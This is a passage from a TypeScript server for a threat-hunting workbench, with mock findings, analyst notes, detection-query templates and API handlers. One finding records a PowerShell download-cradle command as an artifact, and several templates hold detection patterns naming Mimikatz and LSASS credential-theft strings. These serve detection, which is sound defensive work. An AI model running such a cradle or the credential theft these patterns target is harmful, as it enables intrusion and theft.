    ],
    evidence: [
      { type: 'log', path: '/evidence/hunt-002/sysmon_access.log', description: 'Sysmon Event ID 10 capture' },
      { type: 'memory_dump', path: '/evidence/hunt-002/svchost_fake.dmp', description: 'Memory dump of suspicious process' }
    ],
    assignedTo: 'hunter-1',
    createdAt: '2025-01-14T14:22:00Z',
    updatedAt: '2025-01-15T09:15:00Z'
  },
  {
    id: 'find-004',
    huntId: 'hunt-003',
    title: 'SMB Lateral Movement from Compromised Workstation',
    description: 'Multiple SMB connections to IPC$ share from workstation WS-0089 (previously flagged as compromised). Connections targeted domain controller and file servers.',
    severity: 'high',
    category: 'Lateral Movement',
    status: 'confirmed',
    indicators: ['ioc-006'],
    artifacts: [
      { type: 'connection', value: 'WS-0089 -> DC01 (TCP/445)', description: 'SMB session to domain controller' },
      { type: 'connection', value: 'WS-0089 -> FILESRV01 (TCP/445)', description: 'SMB session to file server' }
    ],
    evidence: [
      { type: 'log', path: '/evidence/hunt-003/smb_sessions.evtx', description: 'Windows Security event logs' },
      { type: 'pcap', path: '/evidence/hunt-003/smb_traffic.pcap', description: 'SMB protocol capture' }
    ],
    assignedTo: 'hunter-2',
    createdAt: '2025-01-13T16:30:00Z',
    updatedAt: '2025-01-14T11:00:00Z'
  },
  {
    id: 'find-005',
    huntId: 'hunt-004',
    title: 'Scheduled Task Persistence Discovered',
    description: 'Malicious scheduled task "GoogleUpdateService" created to maintain persistence. Executes PowerShell download cradle every 30 minutes.',
    severity: 'medium',
    category: 'Persistence',
    status: 'remediated',
    indicators: [],
    artifacts: [
      { type: 'scheduled_task', value: '\\Microsoft\\GoogleUpdateService', description: 'Malicious task name' },
      { type: 'command', value: 'powershell -c "IEX(New-Object Net.WebClient).DownloadString(...)"', description: 'Task action command' }
    ],
    evidence: [
      { type: 'log', path: '/evidence/hunt-004/task_creation.log', description: 'Event ID 4698 capture' },
      { type: 'registry', path: '/evidence/hunt-004/task_registry.reg', description: 'Scheduled Tasks registry export' }
    ],
    assignedTo: 'hunter-3',
    createdAt: '2025-01-11T09:15:00Z',
    updatedAt: '2025-01-12T17:00:00Z'
  }
];

const bookmarks: Bookmark[] = [
  { id: 'bm-001', userId: 'hunter-1', itemType: 'indicator', itemId: 'ioc-001', note: 'Critical IOC - block at perimeter', createdAt: '2025-01-15T08:30:00Z' },
  { id: 'bm-002', userId: 'hunter-1', itemType: 'finding', itemId: 'find-001', note: 'Priority investigation - escalate if confirmed', createdAt: '2025-01-15T08:45:00Z' },
  { id: 'bm-003', userId: 'hunter-2', itemType: 'query', itemId: 'query-002', note: 'High-value query for credential hunts', createdAt: '2025-01-14T10:00:00Z' },
  { id: 'bm-004', userId: 'hunter-2', itemType: 'ttp', itemId: 'ttp-002', note: 'Key technique for current investigation', createdAt: '2025-01-14T10:15:00Z' },
  { id: 'bm-005', userId: 'hunter-3', itemType: 'hunt', itemId: 'hunt-004', note: 'Completed successfully - good template', createdAt: '2025-01-12T17:15:00Z' }
];

const notes: Note[] = [
  {
    id: 'note-001',
    huntId: 'hunt-001',
    author: 'hunter-1',
    content: 'Initial investigation confirms beacon pattern. Sleep interval of ~60s with ±15% jitter matches CS default config. Next step: extract Malleable profile from PCAP.',
    createdAt: '2025-01-15T09:00:00Z',
    updatedAt: '2025-01-15T09:00:00Z',
    mentions: ['hunter-2'],
    attachments: []
  },
  {
    id: 'note-002',
    huntId: 'hunt-001',
    author: 'hunter-2',
    content: 'Completed malware sandbox analysis. Confirmed Cobalt Strike 4.7 with custom profile. YARA rule submitted to IOC database. @hunter-1 please review.',
    createdAt: '2025-01-15T11:30:00Z',
    updatedAt: '2025-01-15T11:30:00Z',
    mentions: ['hunter-1'],
    attachments: ['/reports/cs_analysis.pdf']
  },
  {
    id: 'note-003',
    huntId: 'hunt-002',
    author: 'hunter-1',
    content: 'Found correlation between LSASS access events and scheduled task creation on same host. Likely same actor using multiple techniques. Need to check for pass-the-hash evidence.',
    createdAt: '2025-01-14T15:00:00Z',
    updatedAt: '2025-01-14T15:00:00Z',
    mentions: [],
    attachments: []
  },
  {
    id: 'note-004',
    huntId: 'hunt-003',
    author: 'hunter-2',
    content: 'Lateral movement timeline reconstructed. Initial compromise was 72 hours ago. 12 unique hosts contacted via SMB. Recommend immediate isolation of affected systems.',
    createdAt: '2025-01-13T17:00:00Z',
    updatedAt: '2025-01-13T17:00:00Z',
    mentions: ['hunter-3', 'soc-team'],
    attachments: ['/evidence/lateral_movement_timeline.xlsx']
  }
];

const templates: HuntTemplate[] = [
  {
    id: 'tmpl-001',
    name: 'Initial Compromise Detection',
    description: 'Hunt for initial access vectors including phishing, drive-by downloads, and supply chain attacks',
    category: 'Initial Access',
    hypothesis: 'An adversary has gained initial access to our environment through a common attack vector',
    queries: [
      { name: 'Phishing Document Detection', query: "EventID=1 WHERE ParentImage LIKE '%\\outlook.exe%' AND Image LIKE '%\\winword.exe%'", dataSource: 'Sysmon' },
      { name: 'Suspicious Downloads', query: "EventID=1 WHERE Image LIKE '%\\downloads\\%' AND (CommandLine Contains '.exe' OR CommandLine Contains '.zip')", dataSource: 'Sysmon' },
      { name: 'Macro Execution', query: "EventID=4104 WHERE ScriptBlockText Contains 'Shell' OR ScriptBlockText Contains 'WScript.Shell'", dataSource: 'Windows Events' }
    ],
    dataSources: ['Sysmon', 'EDR', 'Email Gateway'],
    estimatedDuration: '2-4 hours',
    difficulty: 'beginner',
    tags: ['phishing', 'initial-access', 'macro', 'download']
  },
  {
    id: 'tmpl-002',
    name: 'Cobalt Strike Hunter',
    description: 'Comprehensive hunt for Cobalt Strike beacon activity and team servers',
    category: 'C2 Detection',
    hypothesis: 'Cobalt Strike or similar C2 framework is being used for command and control',
    queries: [
      { name: 'Beacon Pattern Detection', query: "NetworkConnection WHERE Duration BETWEEN 50 AND 70 AND IntervalConsistency > 90%", dataSource: 'Network' },
      { name: 'CS Process Patterns', query: "ProcessCreation WHERE (ParentImage LIKE '%\\word.exe%' AND Image LIKE '%\\cmd.exe%') OR Image LIKE '%\\powershell.exe' AND CommandLine Contains '-enc'", dataSource: 'Sysmon' },
      { name: 'Malleable C2 Profile', query: "HTTPRequest WHERE (UserAgent Contains 'Mozilla/5.0' AND Path Contains '/api/') OR (Header Contains 'X-Requested-With')", dataSource: 'Proxy' }
    ],
    dataSources: ['Sysmon', 'Network', 'DNS', 'Proxy', 'EDR'],
    estimatedDuration: '4-8 hours',
    difficulty: 'intermediate',
    tags: ['cobalt-strike', 'beacon', 'c2', 'red-team']
  },
  {
    id: 'tmpl-003',
    name: 'Credential Harvesting Hunt',
    description: 'Detect credential theft techniques including LSASS dumping, keylogging, and token theft',
    category: 'Credential Access',
    hypothesis: 'Attackers are actively harvesting credentials to expand access',
    queries: [
      { name: 'LSASS Access', query: "EventID=10 WHERE TargetImage LIKE '%lsass.exe%' AND GrantedAccess Contains '0x1010'", dataSource: 'Sysmon' },
      { name: 'Mimikatz Signatures', query: "ProcessCreation WHERE (CommandLine Contains 'sekurlsa' OR CommandLine Contains 'kerberos::ptt' OR CommandLine Contains 'privilege::debug')", dataSource: 'EDR' },
      { name: 'Token Impersonation', query: "EventID=10 WHERE GrantedAccess Contains '0x0800' AND TargetProcess Contains 'lsass'", dataSource: 'Sysmon' }
    ],
    dataSources: ['Sysmon', 'EDR', 'Windows Events'],
    estimatedDuration: '3-6 hours',
    difficulty: 'intermediate',
    tags: ['credentials', 'mimikatz', 'lsass', 'token']
  },
  {
    id: 'tmpl-004',
    name: 'Lateral Movement Tracker',
    description: 'Track and detect lateral movement across the network using various protocols',
    category: 'Lateral Movement',
    hypothesis: 'An adversary is moving laterally after initial compromise',
    queries: [
      { name: 'SMB Lateral Movement', query: "EventID=5145 WHERE ShareName LIKE '\\\\*\\IPC$' AND RelativeTargetName IN ('svcctl', 'winreg')", dataSource: 'Windows Events' },
      { name: 'RDP Connections', query: "EventID=4624 WHERE LogonType=10 AND AuthenticationPackage='Negotiate' AND NOT ComputerName=Workstation", dataSource: 'Windows Events' },
      { name: 'PSExec Execution', query: "ProcessCreation WHERE CommandLine Contains 'PSEXEC' OR CommandLine Contains 'Admin$'", dataSource: 'Sysmon' },
      { name: 'WMIC Remote', query: "ProcessCreation WHERE Image='wmic.exe' AND CommandLine Contains '/node:'", dataSource: 'Sysmon' }
    ],
    dataSources: ['Windows Events', 'Sysmon', 'Network', 'EDR'],
    estimatedDuration: '4-6 hours',
    difficulty: 'advanced',
    tags: ['lateral-movement', 'smb', 'rdp', 'wmic', 'psexec']
  },
  {
    id: 'tmpl-005',
    name: 'Persistence Mechanism Sweep',
    description: 'Comprehensive sweep for persistence mechanisms across all common locations',
    category: 'Persistence',
    hypothesis: 'Attackers have established persistence to maintain access after initial compromise',
    queries: [
      { name: 'Run Keys', query: "EventID=4657 WHERE ObjectName LIKE '%\\CurrentVersion\\Run%'", dataSource: 'Windows Events' },
      { name: 'Scheduled Tasks', query: "EventID=4698 WHERE TaskName NOT LIKE '%\\Microsoft\\%'", dataSource: 'Windows Events' },
      { name: 'Service Installation', query: "EventID=7045 WHERE ImagePath NOT LIKE '%\\Windows\\%'", dataSource: 'Windows Events' },
      { name: 'WMI Event Subscription', query: "EventID=5861 OR EventID=19 OR EventID=21", dataSource: 'WMI' },
      { name: 'DLL Search Order Hijacking', query: "FileCreation WHERE TargetFilename LIKE '%\\Program Files\\%.dll' AND NOT Signed=True", dataSource: 'Sysmon' }
    ],
    dataSources: ['Windows Events', 'Sysmon', 'WMI', 'EDR'],
    estimatedDuration: '6-10 hours',
    difficulty: 'advanced',
    tags: ['persistence', 'registry', 'services', 'wmi', 'scheduled-tasks']
  },
  {
    id: 'tmpl-006',
    name: 'Data Exfiltration Detector',
    description: 'Detect data exfiltration attempts through various channels',
    category: 'Exfiltration',
    hypothesis: 'Sensitive data is being or has been exfiltrated from the environment',
    queries: [
      { name: 'Large Uploads', query: "NetworkConnection WHERE Direction='Outbound' AND BytesSent>10485760 AND Port In (80, 443)", dataSource: 'Network' },
      { name: 'DNS Tunneling', query: "DnsQuery WHERE QueryLength>50 AND Entropy>4.5 GROUP BY SourceIP HAVING COUNT>100", dataSource: 'DNS' },
      { name: 'Cloud Storage Access', query: "HTTPRequest WHERE Host In ('dropbox.com', 'drive.google.com', 'onedrive.com') AND BytesSent>5242880", dataSource: 'Proxy' },
      { name: 'USB File Copy', query: "EventID=3 WHERE Image Like '%\\explorer.exe%' AND TargetFilename LIKE '%:\\*'", dataSource: 'Sysmon' }
    ],
    dataSources: ['Network', 'DNS', 'Proxy', 'DLP', 'Sysmon'],
    estimatedDuration: '4-8 hours',
    difficulty: 'expert',
    tags: ['exfiltration', 'dns-tunneling', 'cloud', 'usb', 'data-loss']
  }
];

// ===== UTILITY FUNCTIONS =====

function generateId(prefix: string): string {
  return `${prefix}-${Date.now().toString(36)}-${Math.random().toString(36).substr(2, 9)}`;
}

function jsonResponse(data: unknown, status = 200) {
  return new Response(JSON.stringify(data), {
    status,
    headers: { 'Content-Type': 'application/json' }
  });
}

function errorResponse(message: string, status = 400) {
  return jsonResponse({ error: message }, status);
}

// ===== SERVER SETUP =====

const server = Bun.serve({
  port: PORT,
  async fetch(req: Request) {
    const url = new URL(req.url);
    const path = url.pathname;
    const method = req.method;

    // CORS headers
    const corsHeaders = {
      'Access-Control-Allow-Origin': '*',
      'Access-Control-Allow-Methods': 'GET, POST, PUT, DELETE, OPTIONS',
      'Access-Control-Allow-Headers': 'Content-Type, Authorization'
    };

    if (method === 'OPTIONS') {
      return new Response(null, { headers: corsHeaders });
    }

    try {
      // ===== ROOT ENDPOINT =====
      if (path === '/' && method === 'GET') {
        return jsonResponse({
          service: 'Threat Hunting Workbench',
          version: '1.0.0',
          description: 'Proactive threat hunting and hypothesis-driven investigation platform',
          endpoints: {
            health: '/api/health',
            hunts: '/api/hunts',
            hypotheses: '/api/hypotheses',
            queries: '/api/queries',
            indicators: '/api/indicators',
            ttps: '/api/ttps',
            dataSources: '/api/data-sources',
            findings: '/api/findings',
            reports: '/api/reports',
            analytics: '/api/analytics',
            bookmarks: '/api/bookmarks',
            collaboration: '/api/collaboration',
            templates: '/api/templates'
          },
          documentation: 'See README.md for complete API reference'
        }, 200, corsHeaders);
      }

      // ===== HEALTH CHECK =====
      if (path === '/api/health' && method === 'GET') {
        return jsonResponse({
          status: 'healthy',
          timestamp: new Date().toISOString(),
          uptime: process.uptime(),
          version: '1.0.0',
          statistics: {
            totalHunts: hunts.length,
            activeHunts: hunts.filter(h => h.status === 'active').length,
            totalIndicators: indicators.length,
            totalFindings: findings.length,
            totalQueries: savedQueries.length,
            connectedDataSources: dataSources.filter(d => d.status === 'connected').length
          }
        }, 200, corsHeaders);
      }

      // ===== HUNTS API =====
      
      // List all hunts
      if (path === '/api/hunts' && method === 'GET') {
        const statusFilter = url.searchParams.get('status');
        let filteredHunts = [...hunts];
        
        if (statusFilter) {
          filteredHunts = filteredHunts.filter(h => h.status === statusFilter);
        }

        return jsonResponse({
          hunts: filteredHunts,
          total: filteredHunts.length,
          summary: {
            byStatus: {
              planning: hunts.filter(h => h.status === 'planning').length,
              active: hunts.filter(h => h.status === 'active').length,
              paused: hunts.filter(h => h.status === 'paused').length,
              completed: hunts.filter(h => h.status === 'completed').length,
              cancelled: hunts.filter(h => h.status === 'cancelled').length
            },
            byPriority: {
              critical: hunts.filter(h => h.priority === 'critical').length,
              high: hunts.filter(h => h.priority === 'high').length,
              medium: hunts.filter(h => h.priority === 'medium').length,
              low: hunts.filter(h => h.priority === 'low').length
            }
          }
        }, 200, corsHeaders);
      }

      // Create new hunt
      if (path === '/api/hunts/create' && method === 'POST') {
        const body = await req.json();
        const newHunt: Hunt = {
          id: generateId('hunt'),
          name: body.name || 'Untitled Hunt',
          description: body.description || '',
          status: body.status || 'planning',
          priority: body.priority || 'medium',
          hypothesisId: body.hypothesisId,
          assignedTo: body.assignedTo || [],
          createdAt: new Date().toISOString(),
          updatedAt: new Date().toISOString(),
          findings: 0,
          indicators: 0,
          queriesExecuted: 0,
          tags: body.tags || []
        };
        hunts.push(newHunt);
        return jsonResponse({ hunt: newHunt, message: 'Hunt created successfully' }, 201, corsHeaders);
      }

      // Get hunt details
      const huntDetailMatch = path.match(/^\/api\/hunts\/([^/]+)$/);
      if (huntDetailMatch && method === 'GET') {
        const huntId = huntDetailMatch[1];
        const hunt = hunts.find(h => h.id === huntId);
        
        if (!hunt) {
          return errorResponse('Hunt not found', 404);
        }

        const huntFindings = findings.filter(f => f.huntId === huntId);
        const huntIndicators = indicators.filter(i => i.sourceHunt === huntId);
        const huntNotes = notes.filter(n => n.huntId === huntId);

        return jsonResponse({
          ...hunt,
          findings: huntFindings,
          indicators: huntIndicators,
          notes: huntNotes,
          hypothesis: hunt.hypothesisId ? hypotheses.find(h => h.id === hunt.hypothesisId) : null
        }, 200, corsHeaders);
      }

      // Update hunt
      const huntUpdateMatch = path.match(/^\/api\/hunts\/([^/]+)\/update$/);
      if (huntUpdateMatch && method === 'PUT') {
        const huntId = huntUpdateMatch[1];
        const huntIndex = hunts.findIndex(h => h.id === huntId);
        
        if (huntIndex === -1) {
          return errorResponse('Hunt not found', 404);
        }

        const body = await req.json();
        hunts[huntIndex] = {
          ...hunts[huntIndex],
          ...body,
          updatedAt: new Date().toISOString()
        };

        return jsonResponse({ hunt: hunts[huntIndex], message: 'Hunt updated successfully' }, 200, corsHeaders);
      }

      // Complete hunt
      const huntCompleteMatch = path.match(/^\/api\/hunts\/([^/]+)\/complete$/);
      if (huntCompleteMatch && method === 'POST') {
        const huntId = huntCompleteMatch[1];
        const huntIndex = hunts.findIndex(h => h.id === huntId);
        
        if (huntIndex === -1) {
          return errorResponse('Hunt not found', 404);
        }

        hunts[huntIndex].status = 'completed';
        hunts[huntIndex].completedAt = new Date().toISOString();
        hunts[huntIndex].updatedAt = new Date().toISOString();

        return jsonResponse({ hunt: hunts[huntIndex], message: 'Hunt marked as completed' }, 200, corsHeaders);
      }

      // ===== HYPOTHESES API =====

      // Get hypothesis library
      if (path === '/api/hypotheses' && method === 'GET') {
        const statusFilter = url.searchParams.get('status');
        let filteredHypotheses = [...hypotheses];
        
        if (statusFilter) {
          filteredHypotheses = filteredHypotheses.filter(h => h.status === statusFilter);
        }

        return jsonResponse({
          hypotheses: filteredHypotheses,
          total: filteredHypotheses.length,
          tactics: [...new Set(hypotheses.map(h => h.mitreTactic))],
          summary: {
            byStatus: {
              draft: hypotheses.filter(h => h.status === 'draft').length,
              testing: hypotheses.filter(h => h.status === 'testing').length,
              validated: hypotheses.filter(h => h.status === 'validated').length,
              invalidated: hypotheses.filter(h => h.status === 'invalidated').length,
              inconclusive: hypotheses.filter(h => h.status === 'inconclusive').length
            },
            averageConfidence: Math.round(hypotheses.reduce((sum, h) => sum + h.confidence, 0) / hypotheses.length)
          }
        }, 200, corsHeaders);
      }

      // Create hypothesis
      if (path === '/api/hypotheses/create' && method === 'POST') {
        const body = await req.json();
        const newHypothesis: Hypothesis = {
          id: generateId('hyp'),
          title: body.title || 'Untitled Hypothesis',
          description: body.description || '',
          mitreTactic: body.mitreTactic || 'Unknown',
          mitreTechnique: body.mitreTechnique,
          techniqueId: body.techniqueId,
          status: 'draft',
          confidence: body.confidence || 50,
          dataSources: body.dataSources || [],
          queries: [],
          createdAt: new Date().toISOString(),
          updatedAt: new Date().toISOString(),
          author: body.author || 'anonymous'
        };
        hypotheses.push(newHypothesis);
        return jsonResponse({ hypothesis: newHypothesis, message: 'Hypothesis created successfully' }, 201, corsHeaders);
      }

      // ===== QUERIES API =====

      // Get saved queries
      if (path === '/api/queries' && method === 'GET') {
        const category = url.searchParams.get('category');
        const dataSource = url.searchParams.get('dataSource');
        let filteredQueries = [...savedQueries];
        
        if (category) {
          filteredQueries = filteredQueries.filter(q => q.category === category);
        }
        if (dataSource) {
          filteredQueries = filteredQueries.filter(q => q.dataSource === dataSource);
        }

        return jsonResponse({
          queries: filteredQueries,
          total: filteredQueries.length,
          categories: [...new Set(savedQueries.map(q => q.category))],
          dataSources: [...new Set(savedQueries.map(q => q.dataSource))]
        }, 200, corsHeaders);
      }

      // Save query
      if (path === '/api/queries/save' && method === 'POST') {
        const body = await req.json();
        const newQuery: SavedQuery = {
          id: generateId('query'),
          name: body.name || 'Untitled Query',
          description: body.description || '',
          query: body.query || '',
          dataSource: body.dataSource || 'General',
          category: body.category || 'General',
          tags: body.tags || [],
          isPublic: body.isPublic ?? true,
          author: body.author || 'anonymous',
          executions: 0,
          createdAt: new Date().toISOString()
        };
        savedQueries.push(newQuery);
        return jsonResponse({ query: newQuery, message: 'Query saved successfully' }, 201, corsHeaders);
      }

      // Execute query (simulated)
      if (path === '/api/queries/execute' && method === 'POST') {
        const body = await req.json();
        const queryId = body.queryId;
        
        if (queryId) {
          const query = savedQueries.find(q => q.id === queryId);
          if (query) {
            query.executions++;
            query.lastExecuted = new Date().toISOString();
          }
        }

        // Simulate query results
        const mockResults = generateMockQueryResults(body.query || '');
        
        return jsonResponse({
          queryId: queryId,
          query: body.query || '',
          executedAt: new Date().toISOString(),
          executionTimeMs: Math.floor(Math.random() * 2000) + 100,
          resultCount: mockResults.length,
          results: mockResults,
          columns: Object.keys(mockResults[0] || {}),
          message: 'Query executed successfully'
        }, 200, corsHeaders);
      }

      // ===== INDICATORS API =====

      // Get hunted indicators
      if (path === '/api/indicators/hunt' && method === 'GET') {
        const type = url.searchParams.get('type');
        const status = url.searchParams.get('status');
        let filteredIndicators = [...indicators];
        
        if (type) {
          filteredIndicators = filteredIndicators.filter(i => i.type === type);
        }
        if (status) {
          filteredIndicators = filteredIndicators.filter(i => i.status === status);
        }

        return jsonResponse({
          indicators: filteredIndicators,
          total: filteredIndicators.length,
          types: {
            ip: indicators.filter(i => i.type === 'ip').length,
            domain: indicators.filter(i => i.type === 'domain').length,
            hash: indicators.filter(i => i.type === 'hash').length,
            url: indicators.filter(i => i.type === 'url').length,
            email: indicators.filter(i => i.type === 'email').length,
            pattern: indicators.filter(i => i.type === 'pattern').length,
            yara: indicators.filter(i => i.type === 'yara').length
          },
          severities: {
            critical: indicators.filter(i => i.severity === 'critical').length,
            high: indicators.filter(i => i.severity === 'high').length,
            medium: indicators.filter(i => i.severity === 'medium').length,
            low: indicators.filter(i => i.severity === 'low').length,
            info: indicators.filter(i => i.severity === 'info').length
          }
        }, 200, corsHeaders);
      }

      // Add indicator
      if (path === '/api/indicators/add' && method === 'POST') {
        const body = await req.json();
        const newIndicator: Indicator = {
          id: generateId('ioc'),
          type: body.type || 'ip',
          value: body.value || '',
          description: body.description || '',
          source: body.source || 'Manual',
          sourceHunt: body.sourceHunt,
          confidence: body.confidence || 50,
          severity: body.severity || 'medium',
          status: 'new',
          tags: body.tags || [],
          firstSeen: new Date().toISOString(),
          lastSeen: new Date().toISOString(),
          context: body.context || {}
        };
        indicators.push(newIndicator);
        return jsonResponse({ indicator: newIndicator, message: 'Indicator added successfully' }, 201, corsHeaders);
      }

      // ===== TTPs API =====

      // Get all TTPs
      if (path === '/api/ttps' && method === 'GET') {
        const tactic = url.searchParams.get('tactic');
        let filteredTTPs = [...ttps];
        
        if (tactic) {
          filteredTTPs = filteredTTPs.filter(t => t.tactic.toLowerCase() === tactic.toLowerCase());
        }

        return jsonResponse({
          ttps: filteredTTPs,
          total: filteredTTPs.length,
          tactics: [...new Set(ttps.map(t => t.tactic))],
          tacticIds: [...new Set(ttps.map(t => t.tacticId))]
        }, 200, corsHeaders);
      }

      // Get TTP details with queries
      const ttpDetailMatch = path.match(/^\/api\/ttps\/([^/]+)$/);
      if (ttpDetailMatch && method === 'GET') {
        const ttpId = ttpDetailMatch[1];
        const ttp = ttps.find(t => t.id === ttpId || t.techniqueId === ttpId);
        
        if (!ttp) {
          return errorResponse('TTP not found', 404);
        }

        const relatedHypotheses = hypotheses.filter(h => h.techniqueId === ttp.techniqueId);
        const relatedIndicators = indicators.filter(i => i.tags.some(tag => 
          ttp.name.toLowerCase().includes(tag.toLowerCase()) || 
          tag.toLowerCase().includes(ttp.name.split(' ')[0].toLowerCase())
        ));

        return jsonResponse({
          ...ttp,
          relatedHypotheses,
          relatedIndicators,
          mitigationStrategies: getMitigationStrategies(ttp.techniqueId),
          detectionOpportunities: getDetectionOpportunities(ttp.techniqueId)
        }, 200, corsHeaders);
      }

      // ===== DATA SOURCES API =====

      // Get available data sources
      if (path === '/api/data-sources' && method === 'GET') {
        return jsonResponse({
          sources: dataSources,
          total: dataSources.length,
          statusSummary: {
            connected: dataSources.filter(d => d.status === 'connected').length,
            disconnected: dataSources.filter(d => d.status === 'disconnected').length,
            error: dataSources.filter(d => d.status === 'error').length,
            configuring: dataSources.filter(d => d.status === 'configuring').length
          },
          types: [...new Set(dataSources.map(d => d.type))],
          totalRecords: dataSources.reduce((sum, d) => sum + d.recordCount, 0)
        }, 200, corsHeaders);
      }

      // Connect data source
      if (path === '/api/data-sources/connect' && method === 'POST') {
        const body = await req.json();
        const newSource: DataSource = {
          id: generateId('ds'),
          name: body.name || 'New Data Source',
          type: body.type || 'windows_event',
          status: 'configuring',
          connectionString: body.connectionString || '',
          lastSync: null,
          recordCount: 0,
          capabilities: body.capabilities || [],
          retentionDays: body.retentionDays || 30
        };
        dataSources.push(newSource);
        
        // Simulate connection success after delay
        setTimeout(() => {
          const idx = dataSources.findIndex(d => d.id === newSource.id);
          if (idx !== -1) {
            dataSources[idx].status = 'connected';
            dataSources[idx].lastSync = new Date().toISOString();
            dataSources[idx].recordCount = Math.floor(Math.random() * 10000000);
          }
        }, 2000);

        return jsonResponse({ source: newSource, message: 'Data source connection initiated' }, 201, corsHeaders);
      }

      // ===== FINDINGS API =====

      // Get hunt findings
      if (path === '/api/findings' && method === 'GET') {
        const huntId = url.searchParams.get('huntId');
        const severity = url.searchParams.get('severity');
        const status = url.searchParams.get('status');
        let filteredFindings = [...findings];
        
        if (huntId) {
          filteredFindings = filteredFindings.filter(f => f.huntId === huntId);
        }
        if (severity) {
          filteredFindings = filteredFindings.filter(f => f.severity === severity);
        }
        if (status) {
          filteredFindings = filteredFindings.filter(f => f.status === status);
        }

        return jsonResponse({
          findings: filteredFindings,
          total: filteredFindings.length,
          summary: {
            bySeverity: {
              critical: findings.filter(f => f.severity === 'critical').length,
              high: findings.filter(f => f.severity === 'high').length,
              medium: findings.filter(f => f.severity === 'medium').length,
              low: findings.filter(f => f.severity === 'low').length,
              info: findings.filter(f => f.severity === 'info').length
            },
            byStatus: {
              new: findings.filter(f => f.status === 'new').length,
              investigating: findings.filter(f => f.status === 'investigating').length,
              confirmed: findings.filter(f => f.status === 'confirmed').length,
              false_positive: findings.filter(f => f.status === 'false_positive').length,
              remediated: findings.filter(f => f.status === 'remediated').length
            }
          }
        }, 200, corsHeaders);
      }

      // Create finding
      if (path === '/api/findings/create' && method === 'POST') {
        const body = await req.json();
        const newFinding: Finding = {
          id: generateId('find'),
          huntId: body.huntId || '',
          title: body.title || 'Untitled Finding',
          description: body.description || '',
          severity: body.severity || 'medium',
          category: body.category || 'General',
          status: 'new',
          indicators: body.indicators || [],
          artifacts: body.artifacts || [],
          evidence: body.evidence || [],
          assignedTo: body.assignedTo,
          createdAt: new Date().toISOString(),
          updatedAt: new Date().toISOString()
        };
        findings.push(newFinding);
        
        // Update hunt findings count
        if (body.huntId) {
          const hunt = hunts.find(h => h.id === body.huntId);
          if (hunt) {
            hunt.findings++;
          }
        }

        return jsonResponse({ finding: newFinding, message: 'Finding logged successfully' }, 201, corsHeaders);
      }

      // ===== REPORTS API =====

      // Generate hunt report
      if (path === '/api/reports/hunt' && method === 'GET') {
        const huntId = url.searchParams.get('huntId');
        
        if (!huntId) {
          return errorResponse('huntId parameter required', 400);
        }

        const hunt = hunts.find(h => h.id === huntId);
        if (!hunt) {
          return errorResponse('Hunt not found', 404);
        }

        const huntFindings = findings.filter(f => f.huntId === huntId);
        const huntIndicators = indicators.filter(i => i.sourceHunt === huntId);
        const huntNotes = notes.filter(n => n.huntId === huntId);

        return jsonResponse({
          reportId: generateId('report'),
          generatedAt: new Date().toISOString(),
          hunt: {
            ...hunt,
            duration: calculateDuration(hunt.createdAt, hunt.completedAt || new Date().toISOString())
          },
          executiveSummary: generateExecutiveSummary(hunt, huntFindings, huntIndicators),
          findings: {
            total: huntFindings.length,
            items: huntFindings,
            bySeverity: groupBy(huntFindings, 'severity')
          },
          indicators: {
            total: huntIndicators.length,
            items: huntIndicators,
            byType: groupBy(huntIndicators, 'type')
          },
          timeline: generateTimeline(hunt, huntFindings, huntNotes),
          recommendations: generateRecommendations(hunt, huntFindings),
          nextSteps: generateNextSteps(hunt.status)
        }, 200, corsHeaders);
      }

      // ===== ANALYTICS API =====

      // Hunting dashboard analytics
      if (path === '/api/analytics/dashboard' && method === 'GET') {
        const period = url.searchParams.get('period') || '30d';

        return jsonResponse({
          period,
          generatedAt: new Date().toISOString(),
          overview: {
            totalHunts: hunts.length,
            activeHunts: hunts.filter(h => h.status === 'active').length,
            completedHunts: hunts.filter(h => h.status === 'completed').length,
            totalFindings: findings.length,
            criticalFindings: findings.filter(f => f.severity === 'critical').length,
            totalIndicators: indicators.length,
            confirmedIndicators: indicators.filter(i => i.status === 'confirmed').length,
            totalQueries: savedQueries.reduce((sum, q) => sum + q.executions, 0)
          },
          huntingEffectiveness: {
            validationRate: Math.round((hypotheses.filter(h => h.status === 'validated').length / hypotheses.filter(h => h.status !== 'draft').length) * 100) || 0,
            averageConfidence: Math.round(hypotheses.reduce((sum, h) => sum + h.confidence, 0) / hypotheses.length),
            findingsPerHunt: Math.round(findings.length / hunts.filter(h => h.status !== 'planning').length * 10) / 10,
            timeToFirstFinding: '4.2 hours (average)'
          },
          topTactics: getTopTactics(),
          dataSourceCoverage: getDataSourceCoverage(),
          hunterActivity: getHunterActivity(),
          trendData: generateTrendData(period),
          techniqueCoverage: getTechniqueCoverage()
        }, 200, corsHeaders);
      }

      // ===== BOOKMARKS API =====

      // Get bookmarks
      if (path === '/api/bookmarks' && method === 'GET') {
        const userId = url.searchParams.get('userId');
        let filteredBookmarks = [...bookmarks];
        
        if (userId) {
          filteredBookmarks = filteredBookmarks.filter(b => b.userId === userId);
        }

        return jsonResponse({
          bookmarks: filteredBookmarks,
          total: filteredBookmarks.length
        }, 200, corsHeaders);
      }

      // Add bookmark
      if (path === '/api/bookmarks/add' && method === 'POST') {
        const body = await req.json();
        const newBookmark: Bookmark = {
          id: generateId('bm'),
          userId: body.userId || 'anonymous',
          itemType: body.itemType,
          itemId: body.itemId,
          note: body.note || '',
          createdAt: new Date().toISOString()
        };
        bookmarks.push(newBookmark);
        return jsonResponse({ bookmark: newBookmark, message: 'Bookmark added successfully' }, 201, corsHeaders);
      }

      // ===== COLLABORATION API =====

      // Get shared notes
      if (path === '/api/collaboration/notes' && method === 'GET') {
        const huntId = url.searchParams.get('huntId');
        let filteredNotes = [...notes];
        
        if (huntId) {
          filteredNotes = filteredNotes.filter(n => n.huntId === huntId);
        }

        return jsonResponse({
          notes: filteredNotes,
          total: filteredNotes.length,
          contributors: [...new Set(filteredNotes.map(n => n.author))]
        }, 200, corsHeaders);
      }

      // Add note
      if (path === '/api/collaboration/note' && method === 'POST') {
        const body = await req.json();
        const newNote: Note = {
          id: generateId('note'),
          huntId: body.huntId,
          author: body.author || 'anonymous',
          content: body.content || '',
          createdAt: new Date().toISOString(),
          updatedAt: new Date().toISOString(),
          mentions: extractMentions(body.content || ''),
          attachments: body.attachments || []
        };
        notes.push(newNote);
        return jsonResponse({ note: newNote, message: 'Note added successfully' }, 201, corsHeaders);
      }

      // ===== TEMPLATES API =====

      // Get hunt templates
      if (path === '/api/templates' && method === 'GET') {
        const category = url.searchParams.get('category');
        const difficulty = url.searchParams.get('difficulty');
